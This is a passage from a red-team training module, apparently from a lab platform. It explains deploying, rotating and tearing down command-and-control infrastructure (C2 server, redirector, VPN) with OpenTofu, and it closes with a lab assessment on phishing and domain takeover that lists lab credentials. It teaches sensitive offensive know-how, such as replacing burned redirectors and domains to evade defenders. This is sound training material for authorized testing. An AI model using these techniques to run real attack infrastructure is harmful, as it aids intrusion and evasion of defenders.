  - a2dissite 000-default
  - a2dissite default-ssl
  - a2ensite redir.conf
  - systemctl enable apache2
  - systemctl restart apache2
```

The redirector needs to know the C2 server's private IP address, but this is not known until the C2 server exists. Rather than fixing this by hand after deployment, we use a [template file](https://opentofu.org/docs/language/functions/templatefile/) and let OpenTofu fill in the value (`${c2_ip}` in this case). Back in `main.tf`, the `user_data` attribute for the `redir` droplet looks like this:

```hcl
user_data = templatefile("${path.module}/config/redir/cloud-config.yaml.tftpl", {
  c2_ip = digitalocean_droplet.c2.ipv4_address_private
})
```

#### Outputs

[Outputs](https://opentofu.org/docs/language/values/outputs/) define `information/values` that should be provided once the infrastructure is deployed, e.g., the public and private IP address of each server. This is [normally](https://developer.hashicorp.com/terraform/language/style#file-names) defined in `outputs.tf`:

```hcl
output "ipv4" {
  value = {
    "c2" : {
      "private" : digitalocean_droplet.c2.ipv4_address_private
    },
    "redir" : {
      "public" : digitalocean_droplet.redir.ipv4_address
      "private" : digitalocean_droplet.redir.ipv4_address_private
    },
    "vpn" : {
      "public" : digitalocean_droplet.vpn.ipv4_address
      "private" : digitalocean_droplet.vpn.ipv4_address_private
    }
  }
}
```

## Workflow/Commands

With the basics of the OpenTofu language covered, let us look at the various commands we can use to actually build/update/destroy the infrastructure that we have defined.

#### init

First things first, we have to initialize the working directory using the [init](https://opentofu.org/docs/cli/commands/init/) command. Among other things, this installs provider plugins.

```shell
tofu init

Initializing the backend...

Initializing provider plugins...
- Finding cloudflare/cloudflare versions matching "~> 5.0"...
- Finding digitalocean/digitalocean versions matching "~> 2.0"...
- Installing cloudflare/cloudflare v5.29.0...
- Installing digitalocean/digitalocean v2.109.0...
- Installed digitalocean/digitalocean v2.109.0 (signed, key ID F82037E524B9C0E8)
- Installed cloudflare/cloudflare v5.29.0 (signed, key ID C76001609EE3B136)

Providers are signed by their developers.
If you would like to know more about provider signing, you can read about it here:
https://opentofu.org/docs/cli/plugins/signing/

OpenTofu has created a lock file .terraform.lock.hcl to record the provider
selections it made above. Include this file in your version control repository
so that OpenTofu can guarantee to make the same selections by default when
you run "tofu init" in the future.

OpenTofu has been successfully initialized!

You may now begin working with OpenTofu. Try running "tofu plan" to see
any changes that are required for your infrastructure. All OpenTofu commands
should now work.

If you ever set or change modules or backend configuration for OpenTofu,
rerun this command to reinitialize your working directory. If you forget, other
commands will detect it and remind you to do so if necessary.
```

#### validate

We can use the [validate](https://opentofu.org/docs/cli/commands/validate/) command to validate our configuration files. A valid configuration returns a brief answer:

```shell
tofu validate
Success! The configuration is valid.
```

Whereas mistakes result in verbose error messages, useful for debugging:

```shell
tofu validate
╷
│ Error: expected "ip_range" to be a valid IPv4 Value, got 10.200.0.256/24: invalid CIDR address: 10.200.0.256/24
│ 
│   with digitalocean_vpc.default,
│   on main.tf line 23, in resource "digitalocean_vpc" "default":
│   23:   ip_range = "10.200.0.256/24"
│ 
╵
```

#### plan

The [plan](https://opentofu.org/docs/cli/commands/plan/) command lets you see what changes will be made if you choose to create/update the infrastructure:

```shell
tofu plan

OpenTofu used the selected providers to generate the following execution plan. Resource actions are indicated with the following symbols:
  + create

OpenTofu will perform the following actions:

  # cloudflare_dns_record.redir will be created
  + resource "cloudflare_dns_record" "redir" {
      + content                 = (known after apply)
      + created_on              = (known after apply)
      + id                      = (known after apply)
      + include_shadow_metadata = false
      + meta                    = (known after apply)
      + modified_on             = (known after apply)
      + name                    = "rti-1.com"
      + proxiable               = (known after apply)
      + proxied                 = false
      + settings                = (known after apply)
      + tags                    = (known after apply)
      + tags_modified_on        = (known after apply)
      + ttl                     = 60
      + type                    = "A"
      + zone_id                 = "be8248e1d0a7cb3084901553de48fec5"
    }

  # digitalocean_droplet.c2 will be created
  + resource "digitalocean_droplet" "c2" {
      + backups              = false
      + created_at           = (known after apply)
      + disk                 = (known after apply)
      + graceful_shutdown    = false
      + id                   = (known after apply)
      + image                = "ubuntu-26-04-x64"
      + ipv4_address         = (known after apply)
      + ipv4_address_private = (known after apply)
      + ipv6                 = false
      + ipv6_address         = (known after apply)
      + locked               = (known after apply)
      + memory               = (known after apply)
      + monitoring           = false
      + name                 = "rti-c2"
      + price_hourly         = (known after apply)
      + price_monthly        = (known after apply)
      + private_networking   = (known after apply)
      + public_networking    = false
      + region               = "sfo2"
      + resize_disk          = true
      + size                 = "s-1vcpu-1gb"
      + ssh_keys             = (known after apply)
      + status               = (known after apply)
      + tags                 = (known after apply)
      + urn                  = (known after apply)
      + user_data            = "2e101fc2c7738aa4a03f8d7aaec039b80ec761bc"
      + vcpus                = (known after apply)
      + volume_ids           = (known after apply)
      + vpc_uuid             = (known after apply)
    }
...SNIP...

Plan: 8 to add, 0 to change, 0 to destroy.

...SNIP...
```

#### apply

The [apply](https://opentofu.org/docs/cli/commands/apply/) command actually creates the resources/infrastructure. It shows the plan once more, asks for approval (by default), creates/updates everything, and then shows the defined outputs:

```shell
tofu apply

OpenTofu used the selected providers to generate the following execution plan. Resource actions are indicated with the following symbols:
  + create

OpenTofu will perform the following actions:

  # cloudflare_dns_record.redir will be created
  + resource "cloudflare_dns_record" "redir" {
      + content                 = (known after apply)
      + created_on              = (known after apply)
      + id                      = (known after apply)
      + include_shadow_metadata = false
      + meta                    = (known after apply)
      + modified_on             = (known after apply)
      + name                    = "rti-1.com"
      + proxiable               = (known after apply)
      + proxied                 = false
      + settings                = (known after apply)
      + tags                    = (known after apply)
      + tags_modified_on        = (known after apply)
      + ttl                     = 60
      + type                    = "A"
      + zone_id                 = "be8248e1d0a7cb3084901553de48fec5"
    }
...SNIP...

Do you want to perform these actions?
  OpenTofu will perform the actions described above.
  Only 'yes' will be accepted to approve.

  Enter a value: yes

digitalocean_ssh_key.default: Creating...
digitalocean_tag.default: Creating...
...SNIP...

Apply complete! Resources: 8 added, 0 changed, 0 destroyed.

Outputs:

ipv4 = {
  "c2" = {
    "private" = "10.200.0.4"
  }
  "redir" = {
    "private" = "10.200.0.5"
    "public" = "138.197.206.74"
  }
  "vpn" = {
    "private" = "10.200.0.3"
    "public" = "167.172.113.223"
  }
}
```

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> You should always read a plan before applying anything, especially during an ongoing engagement.
    </p>
  </div>
</div>

#### output

We can use the [output](https://opentofu.org/docs/cli/commands/output/) command to view the output again whenever we need.

```shell
tofu output
ipv4 = {
  "c2" = {
    "private" = "10.200.0.4"
  }
  "redir" = {
    "private" = "10.200.0.5"
    "public" = "138.197.206.74"
  }
  "vpn" = {
    "private" = "10.200.0.3"
    "public" = "167.172.113.223"
  }
}
```

Depending on how we defined the output variables, we can get more specific, especially with [jq](https://jqlang.org/), for example:

```shell
tofu output -json ipv4 | jq -r '.vpn.public'
167.172.113.223
```

#### State Encryption

OpenTofu keeps track of what it has created in a file called `terraform.tfstate`. The state file contains everything about your infrastructure, including `IP addresses, resource IDs, and frequently secrets, such as API tokens`. Because state files frequently contain sensitive information, they should never be committed to repositories, and [state encryption](https://opentofu.org/docs/language/state/encryption/) might be considered. In our `main.tf`, AES state encryption using a local [PBKDF2](https://en.wikipedia.org/wiki/PBKDF2) key is defined (but commented out):

```hcl
# OpenTofu state encryption
terraform {
  encryption {
    key_provider "pbkdf2" "local_key" {
      passphrase = trimspace(file("${path.module}/creds/state_encryption.key"))
    }

    method "aes_gcm" "demo" {
      keys = key_provider.pbkdf2.local_key
    }

    state {
      method   = method.aes_gcm.demo
      enforced = true
    }
  }
}
```

An encrypted state file looks like this:

```json
{
  "serial": 3,
  "lineage": "69ae0421-4625-c7b8-1799-c147c3b2a9e5",
  "meta": {
    "key_provider.pbkdf2.local_key": "eyJzYWx0Ij...SNIP..."
  },
  "encrypted_data": "iSjl+Igctu...SNIP...",
  "encryption_version": "v0"
}
```

## Example: Replacing a Redirector

Imagine a defender identified our short-term C2 redirector's IP address. This is where IaC really pays off. With OpenTofu, we can very quickly destroy and create a new redirector by itself:

```shell
tofu apply -replace=digitalocean_droplet.redir
digitalocean_tag.default: Refreshing state... [id=rti]
digitalocean_vpc.default: Refreshing state... [id=772ee0fe-ffb6-4d9e-8672-d063d0861e28]
...SNIP...

OpenTofu used the selected providers to generate the following execution plan. Resource actions are indicated with the following symbols:
  ~ update in-place (current -> planned)
-/+ destroy and then create replacement

OpenTofu will perform the following actions:

  # cloudflare_dns_record.redir will be updated in-place
  ~ resource "cloudflare_dns_record" "redir" {
      ~ content                 = "138.197.206.74" -> (known after apply)
        id                      = "3c52f20bad3cf889e2164b9e2ee2010a"
      ~ modified_on             = "2026-11-29T22:21:40Z" -> (known after apply)
        name                    = "rti-1.com"
        tags                    = []
        # (9 unchanged attributes hidden)
    }

  # digitalocean_droplet.redir will be replaced, as requested
-/+ resource "digitalocean_droplet" "redir" {
      ~ created_at           = "2026-11-29T22:21:08Z" -> (known after apply)
      ~ disk                 = 10 -> (known after apply)
      ~ id                   = "624689450" -> (known after apply)
      ~ ipv4_address         = "138.197.206.74" -> (known after apply)
      ~ ipv4_address_private = "10.200.0.5" -> (known after apply)
      + ipv6_address         = (known after apply)
      ~ locked               = false -> (known after apply)
      ~ memory               = 512 -> (known after apply)
        name                 = "rti-redir-c2"
      ~ price_hourly         = 0.00595 -> (known after apply)
      ~ price_monthly        = 4 -> (known after apply)
      ~ private_networking   = true -> (known after apply)
      ~ public_networking    = true -> (known after apply)
      ~ status               = "active" -> (known after apply)
        tags                 = [
            "rti",
        ]
      ~ urn                  = "do:droplet:624689450" -> (known after apply)
      ~ vcpus                = 1 -> (known after apply)
      ~ volume_ids           = [] -> (known after apply)
        # (11 unchanged attributes hidden)
    }

Plan: 1 to add, 1 to change, 1 to destroy.

Changes to Outputs:
  ~ ipv4 = {
      ~ redir = {
          ~ private = "10.200.0.5" -> (known after apply)
          ~ public  = "138.197.206.74" -> (known after apply)
        }
        # (2 unchanged attributes hidden)
    }

Do you want to perform these actions?
  OpenTofu will perform the actions described above.
  Only 'yes' will be accepted to approve.

  Enter a value: yes

digitalocean_droplet.redir: Destroying... [id=624689450]
digitalocean_droplet.redir: Still destroying... [id=624689450, 10s elapsed]
...SNIP...

Apply complete! Resources: 1 added, 1 changed, 1 destroyed.

...SNIP...
```

In the output above we can see that OpenTofu will create a `new droplet`, with a `new IP address`, and because the DNS record in Cloudflare points at the droplet's IP address, the record will be updated to point at the new redirector once it is deployed. Implants that reached out to `rti-1.com` should pick up the new IP address the next time the domain is resolved.

If the domain itself is burned (it probably is if the IP is), the same approach can be used. We could make the domain a `variable`, for example, and apply changes just as easily. Implants calling out to the old domains would not know, but that is why it is useful to provide fallback domains within the implants themselves.

#### Firewalls

DigitalOcean's [cloud firewalls](https://registry.terraform.io/providers/digitalocean/digitalocean/latest/docs/resources/firewall) can be managed as code too, and we should define the strictest rules possible to keep our assets secure, following the principles we discussed at the beginning of this module:

- The `C2 server` only accepts C2 traffic from the `redirector`, and operator traffic (`22/tcp, 31337/tcp`) from the `VPN server`.
- The `redirector` is the only target-facing asset, so only `80/tcp` and `443/tcp` are open to the internet. `SSH` is only accepted from the VPN server.
- The `VPN server` only accepts `WireGuard` (`51820/udp`) traffic from `operator IPs`.
- Outbound traffic is `denied by default`. Only `DNS`, `HTTP/S` (e.g., package updates, certificate requests), and the specific internal connections each server needs are allowed.

DigitalOcean uses [tags](https://registry.terraform.io/providers/digitalocean/digitalocean/latest/docs/resources/tag) to apply firewalls to specific (groups of) droplets, so we should create a new tag per role, and add it to the respective droplet alongside the existing `rti` tag. Operator IP addresses should be supplied through a new variable in `terraform.tfvars`.

```hcl
# IP ranges operators connect to the VPN from
variable "operator_ips" {
  type = list(string)
}

# Specific tags for firewall purposes
resource "digitalocean_tag" "c2" {
  name = "rti-c2"
}

resource "digitalocean_tag" "redir" {
  name = "rti-redir"
}

resource "digitalocean_tag" "vpn" {
  name = "rti-vpn"
}

# Local variables to avoid retyping the same thing 100x
locals {
  anywhere      = ["0.0.0.0/0", "::/0"]
  vpc_range     = digitalocean_vpc.default.ip_range
  redir_private = "${digitalocean_droplet.redir.ipv4_address_private}/32"
  vpn_private   = "${digitalocean_droplet.vpn.ipv4_address_private}/32"
}

# C2 server (default deny)
resource "digitalocean_firewall" "c2" {
  name = "rti-c2"
  tags = [digitalocean_tag.c2.id]

  # HTTPS listener
  inbound_rule {
    protocol         = "tcp"
    port_range       = "443"
    source_addresses = [local.redir_private]
  }

  # SSH and Sliver multiplayer
  inbound_rule {
    protocol         = "tcp"
    port_range       = "22"
    source_addresses = [local.vpn_private]
  }

  inbound_rule {
    protocol         = "tcp"
    port_range       = "31337"
    source_addresses = [local.vpn_private]
  }

  outbound_rule {
    protocol              = "udp"
    port_range            = "53"
    destination_addresses = local.anywhere
  }

  outbound_rule {
    protocol              = "tcp"
    port_range            = "80"
    destination_addresses = local.anywhere
  }

  outbound_rule {
    protocol              = "tcp"
    port_range            = "443"
    destination_addresses = local.anywhere
  }
}

...SNIP...
```

Note that the firewall rules reference the droplets' private IP addresses (e.g., `digitalocean_droplet.redir.ipv4_address_private`). If we replace the redirector, as we did in the previous example, OpenTofu will automatically update the C2 server's firewall to allow the new redirector's IP address.

#### Teardown

At the end of an engagement, [destroy](https://opentofu.org/docs/cli/commands/destroy/) removes everything `managed by OpenTofu`. Some things fall outside of OpenTofu's state, of course, and should not be forgotten, e.g., API tokens (revoke them), and logs and data which need to be retained for reporting.

```shell
tofu destroy
digitalocean_tag.default: Refreshing state... [id=rti]
digitalocean_ssh_key.default: Refreshing state... [id=61252721]
...SNIP...

OpenTofu used the selected providers to generate the following execution plan. Resource actions are indicated with the following symbols:
  - destroy

OpenTofu will perform the following actions:

  # cloudflare_dns_record.redir will be destroyed
  - resource "cloudflare_dns_record" "redir" {
      - content                 = "138.197.206.74" -> null
      - created_on              = "2026-11-29T23:18:13Z" -> null
      - id                      = "c0ea23b9fbe68112d3ac0e50e94bffcf" -> null
      - include_shadow_metadata = false -> null
      - meta                    = jsonencode({})
      - modified_on             = "2026-11-29T23:18:13Z" -> null
      - name                    = "rti-1.com" -> null
      - proxiable               = true -> null
      - proxied                 = false -> null
      - settings                = {} -> null
      - tags                    = [] -> null
      - ttl                     = 60 -> null
      - type                    = "A" -> null
      - zone_id                 = "be8248e1d0a7cb3084901553de48fec5" -> null
    }
...SNIP...

Plan: 0 to add, 0 to change, 8 to destroy.

Changes to Outputs:
  - ipv4 = {
      - c2    = {
          - private = "10.200.0.4"
        }
      - redir = {
          - private = "10.200.0.5"
          - public  = "138.197.206.74"
        }
      - vpn   = {
          - private = "10.200.0.3"
          - public  = "167.172.113.223"
        }
    } -> null

Do you really want to destroy all resources?
  OpenTofu will destroy all your managed infrastructure, as shown above.
  There is no undo. Only 'yes' will be accepted to confirm.

  Enter a value: yes

cloudflare_dns_record.redir: Destroying... [id=c0ea23b9fbe68112d3ac0e50e94bffcf]
digitalocean_droplet.vpn: Destroying... [id=624699043]
...SNIP...

Destroy complete! Resources: 8 destroyed.
```

---
## Exercise

Your colleague has started porting your infrastructure from [DigitalOcean](https://www.digitalocean.com/) to [OVHcloud](https://www.ovhcloud.com/), and has asked you to review their work so far (see `infra-ovh/`). They are running into a validation error though, and are not sure how to resolve it.

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> You <code>do not</code> need an OVHcloud or Cloudflare account to solve this exercise.
    </p>
  </div>
</div>


# Skills Assessment
---

![](images/module-544-048.png)

`Kestrel Labs` has hired your team for a red team engagement. Kestrel's engineers use a self-developed web portal (`https://ops.kestrellabs.htb`) to manage `DEV02`. As part of the engagement, they have provided you with a low-privileged account (`htb-student`) with read-only access to the portal, so that you can study the authentication flow.

Your objectives are to:

1. Gain code execution on `DEV02`
2. Gain full control of `DEV02`
3. Gain full control of the domain controller, `DC02`

Reconnaissance has identified `Jason Ramos <j.ramos@kestrellabs.htb>` as an engineer with privileged access to the portal, which could make him an interesting target for phishing.

#### Operating Standards

Your team lead has set the following standards for this engagement:

- Targets should `never interact with backend servers directly`.
- Redirectors should `only forward legitimate traffic`.
- Tools should be `delivered from the payload server`.
- Phishing infrastructure `should be clean` (set SPF, DKIM, DMARC records, and remove Gophish/Evilginx IOCs).

#### Lab Reference

| Name | IP | Internal IP | Access | User | Password | TOTP Secret |
| -- | -- | -- | -- | -- | -- | -- |
| `rti-sliver` | DHCP | `172.16.0.10` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-redir-http` | DHCP | `172.16.0.20` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-redir-dns` | DHCP | `172.16.0.30` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-payload` | DHCP | `172.16.0.40` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-gophish` | DHCP | `172.16.0.50` | [Web](https://10.129.245.237:3333) | `htb-student` | `redteaminfra` | - |
| `rti-evilginx` | DHCP | `172.16.0.60` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-mail` | DHCP | `172.16.15.10` | [Web](https://10.129.245.239) | `htb-student@kestrellabs.htb` | `redteaminfra` | - |
| `DC02` | - | `172.16.20.10` | - | - | - | - |
| `DEV02` | DHCP | `172.16.20.20` | [Web](https://10.129.245.245) | `htb-student` | `redteaminfra` | `IKFCQBBXLSFHXMOAZ46A6ASEDY2SKGHA` |
| `rti-smtp` | DHCP | `172.16.25.25` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-ns` | DHCP | `172.16.53.53` | [Web](http://10.129.245.217:5380) | `htb-student` | `redteaminfra` | - |


